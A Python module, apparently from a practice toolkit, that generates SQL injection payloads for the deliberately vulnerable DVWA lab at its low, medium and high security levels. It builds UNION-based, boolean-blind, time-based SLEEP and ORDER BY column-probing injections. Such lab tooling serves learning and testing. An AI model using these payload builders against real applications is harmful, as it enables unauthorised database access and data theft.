"""按 DVWA 安全级别生成注入 payload。

对应源码（vulnerabilities/sqli/source/）：

    low.php     : $_REQUEST['id']，无过滤
                  SELECT first_name, last_name FROM users WHERE user_id = '$id';
    medium.php  : $_POST['id'] + mysqli_real_escape_string，数字上下文
                  SELECT first_name, last_name FROM users WHERE user_id = $id;
    high.php    : $_SESSION['id']（由 session-input.php 写入），带 LIMIT 1
                  SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;

因此：
    low/high  -> 单引号闭合的字符串上下文，需要注释掉尾部
    medium    -> 数字上下文，不需要引号，也不受 real_escape_string 影响
"""

from __future__ import annotations

import re

MARK_A = "0x44534831"   # 十六进制字面量 'DSH1'
MARK_B = "0x44534832"   # 十六进制字面量 'DSH2'
MARK_A_TEXT = "DSH1"
MARK_B_TEXT = "DSH2"

COMMENT_CANDIDATES = ("-- -", "-- ", "#")

_SAFE_TABLE = re.compile(r"^[A-Za-z0-9_$]+$")


def hexstr(text: str) -> str:
    """把字符串转成 MySQL 十六进制字面量，避免 payload 里出现引号。"""
    return "0x" + text.encode("utf-8").hex()


def is_safe_identifier(name: str) -> bool:
    return bool(name) and bool(_SAFE_TABLE.match(name)) and not name.isdigit()


class Payloads:
    """某一安全级别下的 payload 生成器。"""

    def __init__(self, level: str, columns: int = 2, comment: str = "-- -") -> None:
        if level not in ("low", "medium", "high"):
            raise ValueError(f"未知安全级别: {level}")
        self.level = level
        self.columns = max(1, int(columns))
        self.comment = comment

    # -- 基础能力 ----------------------------------------------------
    @property
    def quoted(self) -> bool:
        """参数是否被拼进单引号字符串中。"""
        return self.level in ("low", "high")

    def _union_core(self, exprs: list[str], from_clause: str | None) -> str:
        cols = [e for e in exprs if e]
        while len(cols) < self.columns:
            cols.append("0x2d")          # '-'
        cols = cols[: self.columns]
        core = "UNION SELECT " + ",".join(cols)
        if from_clause:
            core += " FROM " + from_clause
        return core

    # -- 具体 payload -------------------------------------------------
    def union(self, exprs: list[str], from_clause: str | None = None) -> str:
        """联合查询注入，前两列会被页面回显。"""
        core = self._union_core(exprs, from_clause)
        if self.quoted:
            return f"-1' {core}{self.comment}"
        return f"-1 {core}"

    def union_with_comment(self, comment: str, exprs: list[str], from_clause: str | None = None) -> str:
        clone = Payloads(self.level, self.columns, comment)
        return clone.union(exprs, from_clause)

    def boolean(self, condition: str) -> str:
        """布尔盲注：条件为真时页面有数据，为假时无数据。"""
        if self.quoted:
            return f"1' AND ({condition}){self.comment}"
        return f"1 AND ({condition})"

    def order_by(self, index: int) -> str:
        """用于探测列数：序号超过列数时数据库报错。"""
        if self.quoted:
            return f"1' ORDER BY {index}{self.comment}"
        return f"1 ORDER BY {index}"

    def syntax_probe(self) -> str:
        """制造语法错误，判断是否回显数据库报错。"""
        return "1'"

    def time_condition(self, condition: str, seconds: float = 5) -> str:
        """时间盲注：条件成立时让数据库睡眠 seconds 秒。"""
        inner = f"IF(({condition}),SLEEP({seconds}),0)"
        if self.quoted:
            return f"1' AND {inner}{self.comment}"
        return f"1 AND {inner}"

    def time_true(self, seconds: float = 5) -> str:
        return self.time_condition("1=1", seconds)

    def time_false(self, seconds: float = 5) -> str:
        return self.time_condition("1=2", seconds)

    def benign(self) -> str:
        return "1"

    def __repr__(self) -> str:  # pragma: no cover
        return f"Payloads(level={self.level!r}, columns={self.columns}, comment={self.comment!r})"
